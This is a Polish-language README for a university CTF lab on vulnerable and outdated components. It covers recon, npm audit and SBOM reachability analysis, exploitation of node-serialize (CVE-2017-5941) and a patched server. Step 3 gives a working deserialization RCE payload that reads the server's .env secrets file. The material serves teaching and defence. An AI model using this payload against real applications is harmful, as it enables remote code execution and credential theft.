# CTF: OWASP A06:2021 — Vulnerable and Outdated Components

Interaktywne zadanie typu *playground* oraz środowisko demonstracyjne DevSecOps przygotowane w ramach przedmiotu **Bezpieczeństwo aplikacji internetowych i mobilnych (AGH)**.

Projekt ilustruje pełny cykl życia podatności z kategorii **OWASP A06:2021** (oraz **OWASP A03:2025 — Software Supply Chain Failures**): od wycieku manifestu zależności, przez analizę osiągalności (*Reachability Analysis*) i automatyczne bramki SCA w CI/CD, aż po zdalne wykonanie kodu (RCE) i wdrożenie poprawki.

---

## Struktura repozytorium

- `server.js` — podatna aplikacja webowa (*NexusOps Cloud*) wykorzystująca porzuconą bibliotekę `node-serialize@0.0.4` (`CVE-2017-5941`).
- `server.patched.js` — bezpieczna wersja aplikacji po usunięciu komponentów EOL i izolacji zasobów statycznych.
- `client.js` — skrypt frontendowy obsługujący szablony konfiguracji.
- `package.json` / `package-lock.json` — manifesty projektu zawierające aktywną podatną zależność (`node-serialize`) oraz nieużywaną podatną zależność (`lodash@4.17.15`).
- `sbom.json` — wykaz składników oprogramowania (SBOM) wygenerowany w standardzie **CycloneDX**.
- `.github/workflows/main.yml` — automatyczny pipeline CI/CD (GitHub Actions) wykonujący generowanie SBOM oraz skan `npm audit`.
- `.env` — plik konfiguracyjny środowiska zawierający sekrety produkcyjne oraz flagę `CTF_FLAG`.

---

## Wymagania wstępne

- **Node.js** w wersji `18+` (wraz z menedżerem pakietów `npm`)
- **Git**

---

## Instalacja i uruchomienie środowiska

1. Sklonuj repozytorium i przejdź do katalogu projektu:
   ```bash
   git clone https://github.com/MarcinPatrykL/ctf-owasp-a06-supply-chain.git
   cd ctf-owasp-a06-supply-chain
   ```

2. Zainstaluj zależności projektu:
   ```bash
   npm install
   ```

3. Uruchom podatną aplikację CTF:
   ```bash
   npm start
   ```
   Aplikacja będzie dostępna pod adresem: `http://localhost:3000`

---

## Instrukcja odtworzenia demonstracji krok po kroku

### Krok 1: Rekonesans (identyfikacja stosu i wyciek `package.json`)
1. Otwórz w przeglądarce adres `http://localhost:3000` oraz narzędzia deweloperskie (**DevTools `F12` → zakładka Network**).
2. Odśwież stronę (`F5`) i sprawdź:
   - **Nagłówki odpowiedzi HTTP:** `X-Powered-By: Express` oraz `X-Build-Version: 2.4.1-prod` ujawniają środowisko Node.js / Express.
   - **Zasoby statyczne:** Strona ładuje skrypt `/static/client.js`, co wskazuje na mapowanie zasobów pod ścieżką `/static`.
3. Otwórz w przeglądarce adres `http://localhost:3000/static/package.json` — z powodu błędnej konfiguracji `express.static(__dirname)` serwer udostępnia pełny manifest zależności (`lodash@4.17.15` oraz `node-serialize@0.0.4`).
4. Spróbuj otworzyć `http://localhost:3000/static/.env` — serwer zwraca `404 Not Found` (Express domyślnie blokuje pliki rozpoczynające się od kropki).

### Krok 2: Audyt SCA, SBOM i analiza osiągalności (*Reachability*)
1. W drugim oknie terminala uruchom lokalny skaner podatności:
   ```bash
   npm audit
   ```
   *(Ten sam proces można pokazać w zakładce **Actions** repozytorium na GitHubie, gdzie automatyczny audyt blokuje wdrożenie kodem błędu `1`).*
2. Skaner zgłasza podatności w dwóch bibliotekach:
   - **`lodash@4.17.15`** — biblioteka zainstalowana w `package.json`, ale nigdzie niewywoływana w `server.js` (fałszywy alarm / martwa zależność).
   - **`node-serialize@0.0.4`** — biblioteka o statusie **EOL (End of Life)**, wywoływana bezpośrednio w endpoincie `POST /import` na danych od użytkownika. Podatna na krytyczną lukę **CVE-2017-5941 (CVSS 9.8 — RCE)**.

### Krok 3: Eksploitacja (RCE i kradzież pliku `.env`)
Biblioteka `node-serialize` deserializuje funkcje oznaczone prefiksem `_$$ND_FUNC$$_` przy użyciu `eval()`. Dodanie nawiasów `()` na końcu funkcji (wzorzec IIFE) powoduje jej natychmiastowe wykonanie po stronie serwera.

1. Na stronie `http://localhost:3000` wklej w pole konfiguracji następujący payload:
   ```json
   {"service":"_$$ND_FUNC$$_function(){ return require('fs').readFileSync('.env','utf8'); }()"}
   ```
2. Kliknij przycisk **Zastosuj i zweryfikuj konfigurację**.
3. W prawym panelu wyniku wyświetli się pełna zawartość pliku `.env`, w tym hasło do bazy danych, klucz AWS oraz flaga:
   ```text
   CTF_FLAG=AGH{a06_eol_n0de_s3rialize_rce_2026}
   ```

### Krok 4: Weryfikacja załatanej wersji (`server.patched.js`)
1. Uruchom bezpieczną wersję serwera w drugim terminalu:
   ```bash
   node server.patched.js
   ```
2. Otwórz `http://localhost:3001` — wysłanie tego samego payloadu nie wykona kodu, a próba wejścia na `http://localhost:3001/static/package.json` zostanie zablokowana.
3. Wprowadzone zabezpieczenia:
   - Zastąpienie porzuconego `node-serialize` natywnym **`JSON.parse()`**.
   - Usunięcie martwej zależności `lodash` (`npm uninstall lodash node-serialize`).
   - Udostępnienie wyłącznie pliku `/static/client.js` oraz wyłączenie nagłówka `X-Powered-By`.